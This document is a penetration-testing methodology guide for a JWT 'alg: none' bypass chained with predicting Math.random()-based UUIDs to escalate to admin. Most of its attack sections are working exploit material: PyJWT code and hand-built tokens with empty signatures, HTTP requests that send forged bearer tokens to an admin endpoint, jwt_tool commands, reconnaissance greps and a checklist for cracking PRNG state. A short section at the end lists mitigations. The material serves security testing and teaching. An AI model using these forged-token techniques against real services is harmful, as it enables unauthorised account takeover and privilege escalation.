# JWT alg:none with Weak UUID PRNG Privilege Escalation

## Overview

Some web applications use JWTs for API authentication where two compounding weaknesses exist simultaneously: server accepts `alg: "none"` algorithm (meaning no signature is required or verified), and user identifier claim in JWT payload (`userId`) is UUID generated using JavaScript's `Math.random()` — which is not cryptographically secure and is predictable.

Combined, attacker can either directly forge unsigned JWT (if valid admin UUID is already known or obtainable) or crack PRNG state to predict admin's UUID, then construct forged JWT with `alg: "none"` and gain admin-level access. Attack results in both horizontal and vertical privilege escalation without knowing any user's password.

## Indicators of Vulnerability

- JWT header contains `"alg": "HS256"` or similar, but server also accepts `"alg": "none"` (unsigned tokens)
- `userId` (or similar identifier) claim in payload is UUID v4
- JavaScript source files contain UUID generation using `Math.random()` than `crypto.getRandomValues()`
- Server returns `200 OK` ( than `401 Unauthorized`) when token is submitted with empty signature segment and `"alg": "none"` in header
- Two tokens issued at different times share sequential or predictable UUID values

## Variant 1: Direct alg:none Acceptance (no UUID enumeration needed)

### Exploitation Methodology

This variant applies when attacker can obtain or enumerate target user's UUID through other means (e.g., UUID appears in API response, public profile URL, or IDOR vulnerability). Exploit then forges unsigned JWT.

1. Decode existing JWT to identify algorithm and payload structure.
2. Construct new header with `"alg": "none"` and encode it as base64url.
3. Construct desired payload (e.g., replacing `userId` with admin UUID) and encode as base64url.
4. Concatenate header and payload with `.` separator, then append trailing `.` with empty signature.
5. Submit forged token in `Authorization: Bearer` header.

### Example Requests and Responses

**Decode current token to understand its structure:**

```bash
# Extract and decode the payload segment of the JWT
echo 'PAYLOAD_BASE64' | base64 -d
```

Observed payload structure:

```json
{
    "userId": "b08f86af-35da-48f2-8fab-cef3904660bd",
    "ip": "192.0.2.1",
    "browser": "Chrome",
    "os": "Linux"
}
```

**Forge unsigned token using PyJWT:**

```python
import jwt

# Craft an unsigned token — algorithm "none" produces a token with an empty signature
payload = {
    "userId": "target-admin-uuid-here",  # replace with the target's UUID
    "ip": "192.0.2.1",
    "browser": "Chrome",
    "os": "Linux"
}
token = jwt.encode(payload, "", algorithm="none")
# Produces: eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.<base64_payload>.
# Note the trailing dot — the signature segment is empty
```

**Manual construction of forged token:**

```
# Header (base64url of {"typ":"JWT","alg":"none"})
eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0

# Payload (base64url of {"userId":"admin-uuid-here",...})
eyJ1c2VySWQiOiJhZG1pbi11c2VyLWlkIn0

# Full token (note trailing dot = empty signature)
eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJ1c2VySWQiOiJhZG1pbi11c2VyLWlkIn0.
```

**Send forged token:**

```http
GET /admin/endpoint HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOiJBRE1JTl9VVUlEIn0.
```

If server responds with `200 OK` and admin content than `401 Unauthorized`, alg:none bypass is confirmed.

**Using jwt_tool for automated testing:**

```bash
# jwt_tool's -X a flag performs the alg:none attack automatically
python3 jwt_tool.py <original_token> -X a
```

## Variant 2: Math.random() UUID Cracking + alg:none Chain

### Exploitation Methodology

This variant applies when attacker does not already know admin's UUID but application generates UUIDs client-side using `Math.random()`. V8 engine's `Math.random()` PRNG state can be recovered from observed outputs, allowing prediction of UUIDs generated at other times.

1. Locate UUID generation code in JavaScript bundles — grep for `Math.random` and patterns like `xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx`.
2. Collect several UUIDs by registering multiple accounts or observing tokens issued to your own sessions.
3. Recover PRNG state from observed UUID values and predict admin's UUID.
4. Construct forged JWT with `"alg": "none"` and predicted admin UUID.
5. Submit forged token.

### Example Requests and Responses

**Identifying vulnerable UUID generation in JavaScript source:**

```bash
# Search JavaScript bundles for Math.random-based UUID generation
grep -r "Math.random" *.js
grep -r "generateUUID\|uuid\|guid" *.js
```

**Vulnerable UUID generation pattern (common implementation):**

```javascript
// Vulnerable pattern — Math.random() is not cryptographically secure
// The PRNG state can be recovered from as few as ~5 consecutive outputs
function generateUUID() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
        var r = Math.random() * 16 | 0;  // <-- predictable output
        return (c == 'x' ? r : (r & 0x3 | 0x8)).toString(16);
    });
}
```

**Forge JWT with predicted admin UUID:**

```json
// Header — no signature algorithm
{
    "alg": "none",
    "typ": "JWT"
}

// Payload — substitute the predicted admin UUID
{
    "userId": "PREDICTED_ADMIN_UUID",
    "ip": "192.0.2.1",
    "browser": "Chrome",
    "os": "Linux"
}
```

```
# Encoded token (base64url header . base64url payload . [empty])
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOiJQUkVESUNURURfQURNSU5fVVVJRCJ9.
```

**Send forged token to admin endpoint:**

```http
GET /admin/endpoint HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOiJQUkVESUNURURfQURNSU5fVVVJRCJ9.
```

**Reconnaissance commands:**

```bash
# Check for JWT in Authorization headers or cookies during normal app usage
# Decode JWT payload to identify userId field format
echo 'PAYLOAD_BASE64' | base64 -d

# Search for UUID generation in JavaScript files
grep -r "Math.random" *.js
grep -r "generateUUID\|uuid\|guid" *.js

# Test alg:none bypass — forge token with empty signature segment
# Test alg switching — change HS256 to none in header
```

## Validation and Impact Demonstration

- Attempt to access admin-only endpoint with forged token and observe whether server returns `200 OK` with privileged content.
- Try accessing another regular user's resources using that user's UUID in forged token (horizontal escalation).
- Confirm that legitimate signed token with `alg: HS256` still works normally, establishing baseline.

**Testing checklist:**

- [ ] Decode JWT header: note current `alg` value; attempt to change to `none`
- [ ] Check if server rejects unsigned tokens (returns `401`) or accepts them (returns `200`)
- [ ] Inspect JavaScript bundles for UUID generation logic — is `Math.random` used?
- [ ] Check if `userId` in JWT payload corresponds to sequential, predictable, or enumerable value
- [ ] If UUID v4: test whether supplying known admin UUID in forged token grants elevated access
- [ ] If HMAC secret appears weak: attempt brute-force as alternative to alg:none

## Key Takeaways

- `alg: "none"` vulnerability is application-level misconfiguration — most modern JWT libraries reject unsigned tokens by default, but older or manually configured implementations may not.
- `Math.random()` is pseudo-random number generator seeded deterministically in V8; its output is predictable from sufficient number of observed values.
- two weaknesses independently allow privilege escalation; their combination makes exploitation trivially easy.
- Mitigations: (1) whitelist only expected algorithms server-side and explicitly reject `"none"`; (2) use `crypto.randomUUID()` or `uuid` v4 with `crypto.getRandomValues()` for all identifier generation; (3) validate JWT signatures against server's secret or public key on every request.
- Tools: `jwt_tool.py` (`-X a` for alg:none), `jwt.io`, PyJWT for crafting and testing; V8 Math.random predictor for PRNG cracking.
